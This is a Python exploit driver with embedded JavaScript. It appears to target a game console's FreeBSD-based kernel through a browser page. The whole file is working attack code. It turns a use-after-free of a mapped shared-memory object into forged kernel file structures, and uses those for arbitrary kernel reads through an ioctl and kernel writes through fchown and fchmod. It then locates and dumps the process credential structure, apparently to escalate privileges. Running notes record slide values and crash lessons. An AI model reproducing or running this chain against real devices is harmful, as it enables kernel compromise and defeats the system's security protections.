# -*- coding: utf-8 -*-
# fd4.py — 2026-12-18 21:30: THE FORGED FILE, fourth run (page qr). Everything the three runs before proved, in one order, and
#   nothing of what killed or hung them:
#   - the page's pipe holds less than 10 KiB: ONE write of more than 2048 bytes into it blocks the chain for good (qp 21:11, qq 21:18).
#     Every pipe write here is at most 0x800 bytes.
#   - the copies that grow the descriptor table must not run after the free: the page's JavaScript heap would take the freed pages.
#     The table is grown to 10240 descriptors BEFORE the free; after it ONE copy makes it grow (it doubles at 10241: FreeBSD's rule,
#     a hypothesis until step "scan" shows it), then threads are parked so a kernel stack lands in a freed page (proven on qp).
#   - never read_memory from JavaScript; flush the page's beacon queue before replying; no ftruncate of a mapped object; stay under
#     the descriptor limit 12,555; wake no thread.
#   Steps (each answers; the state is kept in fd4-state.json on this Mac):
#     prep            the routing leak (the slide), set-up, fill, touch, the table grown to 10240 descriptors
#     freegrow N      lock, make read-write, truncate, ONE copy, N parked threads — one command
#     right           P +GPU write
#     scan            which freed pages start with a descriptor entry (256 reads of 0x40 bytes) and which hold a parked stack
#     ruler           15 descriptors closed (one per table page, pages 2..16); every table page read in 2 KiB pieces; which page
#                     is which table page, and which descriptor is which entry
#     stack           the stack page read; its own kernel address
#     block           64 consecutive descriptors closed; 64 forged files written into the stack page; their entries written into the
#                     live table page; F_GETFL on the 64 descriptors must return the forged flags
#     kread A N       N dwords from kernel address A through the forged files (ioctl 0x4004a101)
#     kwrite A V0 V1  two dwords at A through fchown on a forged file
#     creds           the file's cred pointer, the cred's first 256 bytes
import ast, json, os, struct, sys, time
sys.path.insert(0, '/tmp/v19/merge')
sys.path.insert(0, '/tmp/v19/work')
import fdlib as L
import kwalk

ast.parse(open(__file__, encoding='utf8').read())
say = L.say
STATE = '/tmp/v19/work/fd4-state.json'
ENTRY, KPAGE = 0x30, 0x4000
PAY0, PAY1 = 0x020007ffffffffff, 0x04000000001fffff
SHMOPS_14_00 = 0xffffffff8277fc98          # the third party's 14.00 constant (untrusted): the shm file-ops table, before the slide
FLAGS = 0x1234567b                          # the third party's forged flags: F_GETFL gave 0x1234007b on their console
CLOSE, FCNTL, IOCTLL, FCHOWN, FCHMOD, SETUID, GETUID, GETEUID, SETGID, GETGID, GETEGID, SETEUID = 6, 92, 54, 123, 124, 23, 24, 25, 181, 47, 43, 183
SHM_IOCTL_4 = 0x4004a101
NSLOT = 64
# the boot's shift: work/slide.py writes it into work/boot.json (the console was restarted on 2026-12-19 at 10:58; the boot
# before had 0x19010000, measured by the routing reply of 2026-12-18 19:50 and by three parked stacks)
GUARD_14_00, S14_00, RESUME_14_00 = 0x83b5fa20, 0xffffffff80e2f414, 0xffffffff808c0f04     # 14.00 values + the shift (99e3f414 − 19010000; 998d0f04 − 19010000)
BOOT = json.load(open('/tmp/v19/work/boot.json')) if os.path.exists('/tmp/v19/work/boot.json') else {'slide': 0x19010000}
SLIDE = BOOT['slide']
S_EXPECTED = (S14_00 + SLIDE) & 0xffffffffffffffff
RESUME = (RESUME_14_00 + SLIDE) & 0xffffffffffffffff


def load():
    return json.load(open(STATE)) if os.path.exists(STATE) else {}


def save(st):
    json.dump(st, open(STATE, 'w'), indent=1)


def entry(fp):
    return struct.pack('<6Q', 0, fp, PAY0, PAY1, 0, 0x780000ffff)


def fake(fdata, fops, flags=FLAGS):
    b = bytearray(0x40)
    struct.pack_into('<Q', b, 0, fdata)
    struct.pack_into('<Q', b, 8, fops)
    struct.pack_into('<I', b, 0x20, 0)
    struct.pack_into('<I', b, 0x24, flags)
    struct.pack_into('<I', b, 0x28, 0x10)
    return bytes(b)


def hexs(b):
    return b.hex()


# ---- the page's JavaScript -------------------------------------------------------------------------
JS_SETUP = r'''
var F = globalThis.zkF = {G: 0x600000000, P: 0x601000000, LEN: 0x400000, zero: -1, gc: -1, sfd: -1, room: -1};
var r = await zkOJob({c: [[5, ['q+0x100', 2, 0, 0, 0, 0]], [5, ['q+0x200', 2, 0, 0, 0, 0]], [482, [1, 2, 0, 0, 0, 0]], [482, [1, 2, 0, 0, 0, 0]]], e: [0, 1, 2, 3], pre: [pre(0x100, '/dev/zero'), pre(0x200, '/dev/gc')]});
F.zero = Number(r.r[0]); F.gc = Number(r.r[1]); F.sfd = Number(r.r[2]); F.room = Number(r.r[3]);
var one = {r: r.r, e: r.e};
if (F.zero < 0 || F.gc < 0 || F.sfd < 0 || F.room < 0) return {one: one, stop: 'an open refused'};
r = await zkOJob({c: [[480, [F.sfd, 0x400000]], [480, [F.room, 0x80000]], [477, [F.P, 0x400000, 0x11, 2, F.sfd, 0]], [477, [F.G, 0x80000, 0x33, 1, F.room, 0]]], e: [0, 1, 2, 3]});
F.P = Number(r.r[2]); F.G = Number(r.r[3]);
F.CMD = F.G + 0x1000; F.IBD = F.G + 0x100; F.ARG = F.G + 0x300; F.TS = F.G + 0x800; F.SRCW = F.G + 0x10000; F.COARSE = F.G + 0x20000; F.WIN = F.G + 0x30000; F.FULL = F.G + 0x60000;
return {one: one, two: {r: r.r, e: r.e}, zero: F.zero, gc: F.gc, sfd: F.sfd, room: F.room, P: zkOHexN(F.P), G: zkOHexN(F.G), ok: (F.P === 0x601000000 && F.G === 0x600000000 && r.r[0] === '0' && r.r[1] === '0')};
'''

JS_FILL = r'''
var t0 = Date.now(), pat = malloc(0x4000), po = pat - Number(zkOB), i, k, r, bad = -1, got = [];
for (i = 0; i < 2048; i++) stage_view.setBigUint64(po + 8 * i, 0x4141414141414141n, true);
F.pat = pat; F.offPat = po;
for (k = 0; k < 256; k += 120) {
  r = await zkOJob({nd: 1, c: Array.from({length: Math.min(120, 256 - k)}, function () { return [4, [F.sfd, pat, 0x4000, 0, 0, 0]]; })});
  for (i = 0; i < r.r.length; i++) { if (r.r[i] !== '16384') { bad = k + i; got.push([k + i, r.r[i]]); break; } }
  if (bad >= 0) break;
}
return {pat: zkOHexN(pat), bad: bad, got: got, ms: Date.now() - t0};
'''

JS_QUARTERS = 'function quarters() { var c = [], i; for (i = 0; i < 1024; i++) c.push([F.P + i * 0x1000, F.COARSE + i * 0x40, 0x40]); return c; }\n'

JS_TOUCH = r'''
bufs();
var t0 = Date.now(), r = await gpu(quarters(), 150000000), pairs = [], i;
if (r.r[0] !== '0') return {stop: 'the submit gave ' + r.r[0] + ' errno ' + r.e};
for (i = 0; i < 8; i++) pairs.push([F.COARSE + i * 0x400, F.bufA + i * 0x400, 0x400]);
await transfer(pairs);
var sent = 0;
for (i = 0; i < 128; i++) if (stage_view.getBigUint64(F.offA + 8 * i, true) === 0x4141414141414141n) sent++;
return {ioctl: r.r[0], checked: 128, sentinel_qwords: sent, ms: Date.now() - t0};
'''


def js_freegrow(thr, ctx, tid):
    return r'''
var t0 = Date.now(), r = await zkOJob({c: [[203, [F.P, F.LEN]]], e: [0]});
if (r.r[0] !== '0') return {stop: 'mlock gave ' + r.r[0] + ' errno ' + r.e};
var r1 = await zkOJob({c: [[74, [F.P, F.LEN, 0x13]], [480, [F.sfd, 0]]], e: [0, 1]});
var t1 = Date.now(), r2 = await zkOJob({c: [[41, [F.zero]]], e: [0]});
var t2 = Date.now(), n = 0, bad = -1, k, i;
for (k = 0; k < %d; k += 12) {
  r = await zkOJob({c: Array.from({length: 12}, function () { return [430, [%d, %d, 0, 0, 0, 0]]; }), e: [0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11]});
  for (i = 0; i < 12; i++) { if (r.r[i] === '0') n++; else { bad = k + i; break; } }
  if (bad >= 0) break;
}
return {free: {r: r1.r, e: r1.e}, onecopy: {r: r2.r, e: r2.e}, threads: n, bad: bad, free_ms: t1 - t0, copy_ms: t2 - t1, threads_ms: Date.now() - t2};
''' % (thr, ctx, tid)


JS_TABLE_SCAN = r'''
bufs();
var c = [], i, o, g, hits = [], PAY0 = 0x20007ffffffffffn, PAY1 = 0x40000000001fffffn;
for (i = 0; i < 256; i++) c.push([F.P + i * 0x4000, F.WIN + i * 0x40, 0x40]);
g = await gpu(c, 150000000);
if (g.r[0] !== '0') return {stop: 'the submit gave ' + g.r[0]};
await transfer([[F.WIN, F.bufA, 0x800], [F.WIN + 0x800, F.bufA + 0x800, 0x800]]);
for (i = 0; i < 256; i++) { for (o = 0; o <= 4; o += 2) { if (stage_view.getBigUint64(F.offA + i * 0x40 + 8 * o, true) === PAY0 && stage_view.getBigUint64(F.offA + i * 0x40 + 8 * (o + 1), true) === PAY1) { hits.push(i + ':' + (o * 8).toString(16)); break; } } }
return {hits: hits};
'''


def js_pagescan(pages):
    return r'''
bufs();
var pages = [%s], out = [], i, p, g, j, pairs, o, m, first, n, miss, nm, cnt, best, bestn, key, fp, k = 0, PAY0 = 0x20007ffffffffffn, PAY1 = 0x40000000001fffffn;
function Q(x) { return x < 0x2000 ? stage_view.getBigUint64(F.offA + x, true) : stage_view.getBigUint64(F.offB + x - 0x2000, true); }
for (i = 0; i < pages.length; i++) {
  p = pages[i];
  g = await gpu([[F.P + p * 0x4000, F.WIN, 0x4000]], 60000000);
  if (g.r[0] !== '0') return {stop: 'the submit gave ' + g.r[0], at: p, out: out};
  pairs = [];
  for (j = 0; j < 8; j++) pairs.push([F.WIN + j * 0x800, (j < 4 ? F.bufA + j * 0x800 : F.bufB + (j - 4) * 0x800), 0x800]);
  await transfer(pairs);
  first = -1;
  for (o = 0; o + 0x30 <= 0x4000; o += 8) { if (Q(o + 8) === PAY0 && Q(o + 16) === PAY1) { first = o; break; } }
  n = 0; miss = []; nm = 0; zero = []; cnt = {}; best = ''; bestn = 0;
  if (first >= 0) {
    for (m = 0; first + m * 0x30 + 0x30 <= 0x4000; m++) {
      o = first + m * 0x30;
      if (Q(o + 8) === PAY0 && Q(o + 16) === PAY1) { n++; fp = Q(o); if (fp === 0n && zero.length < 8) zero.push(o); key = fp.toString(16); cnt[key] = (cnt[key] || 0) + 1; if (cnt[key] > bestn) { bestn = cnt[key]; best = key; } }
      else { nm++; if (miss.length < 8) miss.push(o); }
    }
  }
  out.push({p: p, first: first, n: n, nm: nm, miss: miss, zero: zero, rep: best, repn: bestn});
  k++;
  if ((k & 3) === 0) await sleep(30);
}
return out;
''' % ', '.join(str(x) for x in pages)


JS_KREAD = r'''
bufs();
var T = %d, n = %d, out = [], i, r, c = [], bad = [];
for (i = 0; i < n; i++) c.push([54, [T + i, %d, F.bufB + 4 * i, 0, 0, 0]]);
r = await zkOJob({c: c});
for (i = 0; i < n; i++) { if (r.r[i] === '0') out.push(stage_view.getUint32(F.offB + 4 * i, true)); else { out.push(-1); if (bad.length < 6) bad.push(i + ':' + r.r[i]); } }
return {ret: r.r.slice(0, 4), bad: bad, v: out};
'''


def js_kwrite(slots):
    """slots = [(fd, syscall, [args])] with errno wanted; twelve a job"""
    rows = ', '.join('[%d, [%s]]' % (s, ', '.join(str(a) for a in args)) for fd, s, args in slots)
    fds = ', '.join(str(fd) for fd, s, args in slots)
    return r'''
var calls = [%s], fds = [%s], r, out = [], k, m, i;
for (k = 0; k < calls.length; k += 12) {
  m = Math.min(12, calls.length - k);
  r = await zkOJob({c: calls.slice(k, k + m), e: Array.from({length: m}, function (v, j) { return j; })});
  for (i = 0; i < m; i++) out.push([fds[k + i], r.r[i], r.e[i]]);
}
return out;
''' % (rows, fds)


JS_GETFL = r'''
var fds = [%s], r, out = [], k, m, i, c;
for (k = 0; k < fds.length; k += 40) {
  m = Math.min(40, fds.length - k);
  c = [];
  for (i = 0; i < m; i++) c.push([92, [fds[k + i], 3, 0, 0, 0, 0]]);
  r = await zkOJob({c: c});
  for (i = 0; i < m; i++) out.push(r.r[i]);
}
return out;
'''


# ---- the Mac side -----------------------------------------------------------------------------------
def run(code, label, timeout=60.0):
    v = L.js(code, label, timeout)
    say(json.dumps(v, ensure_ascii=False)[:6000])
    return v


def page_k(info, ruler):
    """which table page the stale page is: the one closed descriptor whose entry is missing here tells it"""
    for o in list(info.get('miss', [])) + list(info.get('zero', [])):
        for f in ruler:
            v = f * ENTRY - o
            if v >= 0 and v % KPAGE == 0:
                k = v // KPAGE
                if info['first'] < 0 or (k * KPAGE + info['first']) % ENTRY == 0:
                    return k, o, f
    return None, None, None


def fd_of(k, off):
    return (k * KPAGE + off) // ENTRY


def off_of(k, fd):
    return fd * ENTRY - k * KPAGE


def stack_base(d, wrap):
    import collections
    q = struct.unpack('<2048Q', d)
    bases = collections.Counter()
    for i in range(0x3400 // 8, 0x3a48 // 8):
        v = q[i]
        if 0xffff800000000000 <= v < 0xffffffff00000000:
            bases[v & ~0x3fff] += 1
    say('the stack page: +0x3a18 %016x (the wrapper + 5 is %016x); +0x34b8 %016x; +0x34d8 %016x; +0x34e0 %016x; +0x3a60 %016x' % (q[0x3a18 // 8], wrap + 5, q[0x34b8 // 8], q[0x34d8 // 8], q[0x34e0 // 8], q[0x3a60 // 8]))
    if q[0x3a18 // 8] != wrap + 5:
        raise SystemExit('this is not the parked thread frame: +0x3a18 is not the wrapper + 5')
    if q[0x34b8 // 8] != S_EXPECTED:
        raise SystemExit('ANOTHER BOOT: the return into mi_switch is %016x, not %016x — the slide is not %x' % (q[0x34b8 // 8], S_EXPECTED, SLIDE))
    base, n = bases.most_common(1)[0]
    low = next((8 * i for i, v in enumerate(q) if v), 0x4000)
    say('the page\'s own address %016x (%d frame pointers agree); the first used byte is at +%#x' % (base, n, low))
    if n < 5 or low < 0x3000:
        raise SystemExit('the frame is not what was expected')
    return base


def main():
    step = sys.argv[1] if len(sys.argv) > 1 else ''
    st = load()
    say('fd4.py %s %s %s' % (time.strftime('%H:%M:%S'), step, ' '.join(sys.argv[2:])))
    ping = kwalk.real_send('zkOPing', 'the page', 20.0)
    say('page %s, run %s; module %s; %s polls, %s commands' % (ping.get('tag'), ping.get('run'), ping.get('module'), ping.get('polls'), ping.get('done')))
    assert ping.get('run') not in ('44:294', '44:295', '44:296'), 'a stale answer from a dead page'
    if ping.get('run') != st.get('run'):
        st = {'run': ping.get('run')}
        save(st)

    if step == 'prep':
        st.update(slide=SLIDE, boot_check=None)
        v = run(JS_SETUP, 'fd4 setup')
        if not v.get('ok'):
            raise SystemExit('the set-up did not give what was asked')
        zfd = int(v['zero'])
        run(JS_FILL, 'fd4 fill', 120.0)
        v = L.js(L.COMMON + JS_QUARTERS + JS_TOUCH, 'fd4 touch', 120.0)
        say(json.dumps(v)[:400])
        if v.get('sentinel_qwords') != 128:
            raise SystemExit('the touch did not bring the sentinel back')
        v = L.dups(10219, zfd)
        if v['last'] != '10239':
            raise SystemExit('the table is not at 10240 descriptors: the last copy is fd %s' % v['last'])
        st['fds'] = 10240
    elif step == 'freegrow':
        thr = int(sys.argv[2], 0) if len(sys.argv) > 2 else 48
        assert 0 <= thr <= 240
        g = L.gadgets()
        room = L.thread_room(g)
        v = run(js_freegrow(thr, room['CTX'], room['TID']), 'fd4 freegrow %d' % thr, 120.0)
        if v.get('onecopy', {}).get('r') != ['10240']:
            raise SystemExit('the one copy did not give descriptor 10240: %s' % v)
        st['threads'] = v['threads']
    elif step == 'right':
        r, _ = L.call([(74, [0x601000000, 0x400000, 0x33], 'e')], 'mprotect P +GPU write')
        if r[0] != 0:
            raise SystemExit('the right was not given')
    elif step == 'scan':
        v = run(JS_TABLE_SCAN, 'fd4 table scan', 120.0)
        hits = [int(h.split(':')[0]) for h in v.get('hits', [])]
        g = L.gadgets()
        st['wrap'] = g['wrap']
        sc = L.stack_scan(g['wrap'])
        st['table_pages'], st['stack_pages'] = hits, sc.get('hits', [])
        say('table pages %d: %s' % (len(hits), hits))
        if not hits:
            say('NO TABLE PAGE: the one copy did not make the table grow into the freed pages (the doubling hypothesis is wrong, or the pages were taken)')
    elif step == 'ruler':
        ruler = [1000 + 341 * j for j in range(15)]
        L.call([(CLOSE, [fd], None) for fd in ruler], 'close the fifteen rulers')
        pages = st['table_pages']
        v = L.js(js_pagescan(pages), 'fd4 pagescan %d pages' % len(pages), 400.0)
        if isinstance(v, dict) and (v.get('threw') or v.get('stop')):
            raise SystemExit('the pagescan stopped: %s' % json.dumps(v)[:500])
        maps = {}
        for info in v:
            k, o, f = page_k(info, ruler)
            say('page %3d: first entry +%s, %d entries, %d missing %s, common file %s x%d → table page %s (by descriptor %s)' % (
                info['p'], '-' if info['first'] < 0 else '%#x' % info['first'], info['n'], info['nm'], ['%#x' % x for x in info['miss'] + info.get('zero', [])], info['rep'], info['repn'], k, f))
            if k is not None:
                maps[k] = dict(stale=info['p'], first=info['first'], ruler_fd=f, ruler_off=o, rep=info['rep'])
        st['maps'] = {str(k): m for k, m in maps.items()}
        st['ruler'] = ruler
        say('mapped table pages: %s' % sorted(maps))
        if not maps:
            raise SystemExit('no live table page among the freed pages')
        # the block: in the page of the first mapped ruler, 64 consecutive descriptors
        k = min(maps)
        m = maps[k]
        f = m['ruler_fd']
        chosen = None
        for b0 in (f + 2, f - NSLOT - 1):
            o = off_of(k, b0)
            if b0 > 20 and o >= 0 and o + NSLOT * ENTRY <= KPAGE:
                chosen = (b0, o)
                break
        if not chosen:
            raise SystemExit('no room for the block in table page %d' % k)
        b0, o = chosen
        st['block'] = dict(k=k, b0=b0, off=o, stale=m['stale'], rep=m['rep'])
        save(st)
        say('the block: descriptors %d..%d = table page %d + %#x (stale page %d)' % (b0, b0 + NSLOT - 1, k, o, m['stale']))
    elif step == 'stack':
        sp = int(sys.argv[2], 0) if len(sys.argv) > 2 else st['stack_pages'][0]
        d = L.peek(sp, 0, 0x4000)
        open('/tmp/v19/work/console/fd4-%s-stack%d.bin' % (L.STAMP, sp), 'wb').write(d)
        base = stack_base(d, st['wrap'])
        st['stack'] = dict(stale=sp, base=base)
        say('the stack page %d is at %#x; the forged files go to %#x' % (sp, base, base + 0x1000))
    elif step == 'block':
        b = st['block']
        r, _ = L.call([(CLOSE, [fd], None) for fd in range(b['b0'], b['b0'] + NSLOT)], 'close the block of %d descriptors' % NSLOT)
        say('closed: %d of %d answered 0' % (sum(1 for x in r if x == 0), NSLOT))
        fops = (SHMOPS_14_00 + st['slide']) & 0xffffffffffffffff
        st['fops'] = fops
        base = st['stack']['base']
        L.poke(st['stack']['stale'], 0x2000, b'\x44\x43\x42\x41' * 64)          # a marker the forged files will be asked for
        files = b''.join(fake((base + 0x2000 + 4 * i - 0xbc) & 0xffffffffffffffff, fops) for i in range(NSLOT))
        L.poke(st['stack']['stale'], 0x1000, files)
        L.poke(b['stale'], b['off'], b''.join(entry(base + 0x1000 + 0x40 * i) for i in range(NSLOT)))
        v = L.js(JS_GETFL % ', '.join(str(b['b0'] + i) for i in range(NSLOT)), 'F_GETFL on the block', 60.0)
        say('F_GETFL: %s' % v)
        vals = set(str(x) for x in v) if isinstance(v, list) else None
        st['getfl'] = sorted(vals)[:6] if vals else None
        say('the forged flags: %s' % [hex(int(x)) for x in vals] if vals else None)
        if vals != {str(FLAGS & ~0xff00)}:
            raise SystemExit('F_GETFL did not return the forged flags on every descriptor of the block: nothing more is done')
        v = L.js(JS_KREAD % (b['b0'], NSLOT, SHM_IOCTL_4), 'the forged files asked for the marker', 60.0)
        say('the ioctl through the forged files: %s' % json.dumps(v)[:700])
        if not (isinstance(v, dict) and v.get('bad') == [] and all((x & 0xffffffff) == 0x41424344 for x in v['v'])):
            raise SystemExit('the read through the forged files did not give the marker: nothing more is done')
    elif step == 'kread':
        a = int(sys.argv[2], 0)
        n = int(sys.argv[3], 0) if len(sys.argv) > 3 else 8
        assert 1 <= n <= NSLOT
        b = st['block']
        fops = st['fops']
        L.poke(st['stack']['stale'], 0x1000, b''.join(fake((a + 4 * i - 0xbc) & 0xffffffffffffffff, fops) for i in range(NSLOT)))
        v = L.js(JS_KREAD % (b['b0'], n, SHM_IOCTL_4), 'read %d dwords at %#x' % (n, a), 60.0)
        say('dwords at %#x: %s' % (a, ' '.join('%08x' % (x & 0xffffffff) for x in v['v'])))
        st.setdefault('reads', []).append([a, n, v['v']])
        save(st)
    elif step == 'wtest':
        b = st['block']
        base = st['stack']['base']
        sp = st['stack']['stale']
        L.poke(sp, 0x2000, b'\x00' * 0x100)
        L.poke(sp, 0x1000 + 0x40 * 62, fake((base + 0x2080 - 0xbc) & 0xffffffffffffffff, st['fops']))
        L.poke(sp, 0x1000 + 0x40 * 63, fake((base + 0x2090 - 0x14) & 0xffffffffffffffff, st['fops']))
        v = L.js(js_kwrite([(b['b0'] + 62, FCHMOD, [b['b0'] + 62, 0x1ab, 0, 0, 0, 0]), (b['b0'] + 63, FCHOWN, [b['b0'] + 63, 0x11223344, 0x55667788, 0, 0, 0])]), 'fchmod and fchown on the stack page', 60.0)
        say('fchmod(0x1ab) and fchown(0x11223344, 0x55667788) → %s' % v)
        L.poke(sp, 0x1000 + 0x40 * 62, fake((base + 0x2000 - 0xbc) & 0xffffffffffffffff, st['fops']))
        L.poke(sp, 0x1000 + 0x40 * 63, fake((base + 0x2020 - 0xbc) & 0xffffffffffffffff, st['fops']))
        v = L.js(JS_KREAD % (b['b0'] + 62, 2, SHM_IOCTL_4), 'read the test area back (two dwords each)', 60.0)
        say('at +0x2000: %08x %08x; at +0x2020: %08x %08x (fchmod wrote at +0x2080, fchown at +0x2090)' % tuple(x & 0xffffffff for x in v['v']))
    elif step == 'kwrite':
        a = int(sys.argv[2], 0)
        w0, w1 = int(sys.argv[3], 0) & 0xffffffff, int(sys.argv[4], 0) & 0xffffffff
        slot = int(sys.argv[5], 0) if len(sys.argv) > 5 else NSLOT - 1
        b = st['block']
        fops = st['fops']
        L.poke(st['stack']['stale'], 0x1000 + 0x40 * slot, fake((a - 0x14) & 0xffffffffffffffff, fops))
        v = L.js(js_kwrite([(b['b0'] + slot, FCHOWN, [b['b0'] + slot, w0, w1, 0, 0, 0])]), 'fchown: two dwords at %#x' % a, 60.0)
        say('fchown → %s' % v)
    elif step == 'creds':
        b = st['block']
        fp = int(b['rep'], 16)
        say('the copied file\'s own address: %#x' % fp)
        out = {}
        for a, n in ((fp + 0x10, 4), ):
            L.poke(st['stack']['stale'], 0x1000, b''.join(fake((a + 4 * i - 0xbc) & 0xffffffffffffffff, st['fops']) for i in range(NSLOT)))
            v = L.js(JS_KREAD % (b['b0'], n, SHM_IOCTL_4), 'read %d dwords at %#x' % (n, a), 60.0)
            say('dwords at %#x: %s' % (a, ' '.join('%08x' % (x & 0xffffffff) for x in v['v'])))
            out[a] = v['v']
        w = out[fp + 0x10]
        cred = (w[1] << 32) | w[0]
        st['cred'] = cred
        say('the file\'s cred pointer (two dwords at +0x10, +0x14): %#x' % cred)
        L.poke(st['stack']['stale'], 0x1000, b''.join(fake((cred + 4 * i - 0xbc) & 0xffffffffffffffff, st['fops']) for i in range(NSLOT)))
        v = L.js(JS_KREAD % (b['b0'], NSLOT, SHM_IOCTL_4), 'the cred: 256 bytes', 60.0)
        for i in range(0, NSLOT, 4):
            say('   cred +%03x: %s' % (4 * i, ' '.join('%08x' % (x & 0xffffffff) for x in v['v'][i:i + 4])))
        st['cred_words'] = v['v']
        save(st)
    elif step == 'ids':
        r, _ = L.call([(GETUID, [], 'e'), (GETEUID, [], 'e'), (GETGID, [], 'e'), (GETEGID, [], 'e')], 'getuid geteuid getgid getegid')
    else:
        say('steps: prep | freegrow N | right | scan | ruler | stack | block | kread A N | kwrite A V0 V1 | creds | ids')
    save(st)
    L.alive(step or 'ping')


if __name__ == '__main__':
    main()
